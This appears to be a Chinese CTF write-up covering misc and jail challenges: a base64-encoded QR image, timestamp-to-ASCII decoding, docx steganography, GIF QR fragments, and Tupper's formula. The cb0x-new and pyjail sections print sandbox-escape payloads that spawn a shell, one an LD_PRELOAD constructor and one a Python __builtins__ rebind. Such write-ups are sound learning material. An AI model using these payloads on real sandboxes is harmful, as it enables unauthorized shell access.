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
```

base64转图片得到一个二维码，扫描后得到flag

![](./images/06.webp)

## time

文本里的1124789000是时间戳，联系每个文本的修改时间不难想到是用时间代表某个字符，把文本的时间戳都转化后可以很明显发现文本的修改时间时间戳和文本里的时间戳差值就是ascii码，所以写一个脚本提取即可：

```
import os
from datetime import datetime
​
time_diffs = []
​
fixed_time = datetime.fromtimestamp(1124789000)  # 固定时间（UNIX时间戳）
​
for i in range(0,38):
        filename="change{}.txt".format(i)
        mtime = os.path.getmtime(filename)
        file_time = datetime.fromtimestamp(int(mtime))
        time_diff = (file_time - fixed_time).total_seconds()
        time_diffs.append(int(time_diff))
​
print(time_diffs)
```

```
[102, 108, 97, 103, 123, 101, 51, 48, 100, 97, 57, 52, 48, 101, 101, 102, 57, 55, 49, 56, 102, 49, 100, 98, 99, 52, 97, 48, 100, 48, 99, 100, 101, 49, 101, 99, 98, 125]
```

然后ascii码转字符串：

```
time_diffs=[102, 108, 97, 103, 123, 101, 51, 48, 100, 97, 57, 52, 48, 101, 101, 102, 57, 55, 49, 56, 102, 49, 100, 98, 99, 52, 97, 48, 100, 48, 99, 100, 101, 49, 101, 99, 98, 125]
result = ''.join([chr(i) for i in time_diffs])
print(result)
```

flag{e30da940eef9718f1dbc4a0d0cde1ecb}

## 图片的密码

把docx改为zip后缀，解压后可以在docProps文件夹看到密码文本：kg318v，查看图片有很明显的PixelJihad特征，使用<http://tools.jb51.net/aideddesign/img_add_info>对图片进行解密即可

![](./images/07.webp)

## easymisc

change19里有一个二维码，扫描后得到一个网盘链接，下载后获得一个tar文件，解压后在E:\game\a12553183e6feaa32744e405985000f41591bdff85f9d81967a6405196e3a71a\layer\mnt发现一个gif图片，里面是四个二维码碎片不断跳转，一张一张截图出来拼凑成一个完整的二维码，扫描后得到flag

![](./images/08.webp)

## cb0x-new

参考<https://www.cnblogs.com/BOHB-yunying/p/11691382.html>，用

```
__attribute__ ((__constructor__)) void preload (void)
{
    system('/bin/bash');
}
```

在main.c执行之前预加载恶意命令即可

```
X19hdHRyaWJ1dGVfXyAoKF9fY29uc3RydWN0b3JfXykpIHZvaWQgcHJlbG9hZCAodm9pZCkKewogICAgc3lzdGVtKCcvYmluL2Jhc2gnKTsKfQ==
```

![](./images/09.webp)

## pyjail

![](./images/10.webp)

很明显是上次[ångstromCTF2023](https://fushuling.com/index.phphttps://fushuling-1309926051.cos.ap-shanghai.myqcloud.com/2023/05/01/angstromctf2023/)那个pyjail的原题，用之前那个payload就行了：

```
(__builtins__:=__import__('os'))and((lambda:system('sh'))())
```

## qrsea

十进制转化，图片一共有10个大小，从小到大正好转化成0-9

```
import qrcode
from PIL import Image

res = ""

for i in range(0, 531):
    qrcode = Image.open(str(i) + ".png")
    res += str(qrcode.size[0] // 29 - 1)  # 将分辨率字符串附加到 res 后面

print(res)
```

然后去https://tuppers-formula.ovh/转flag
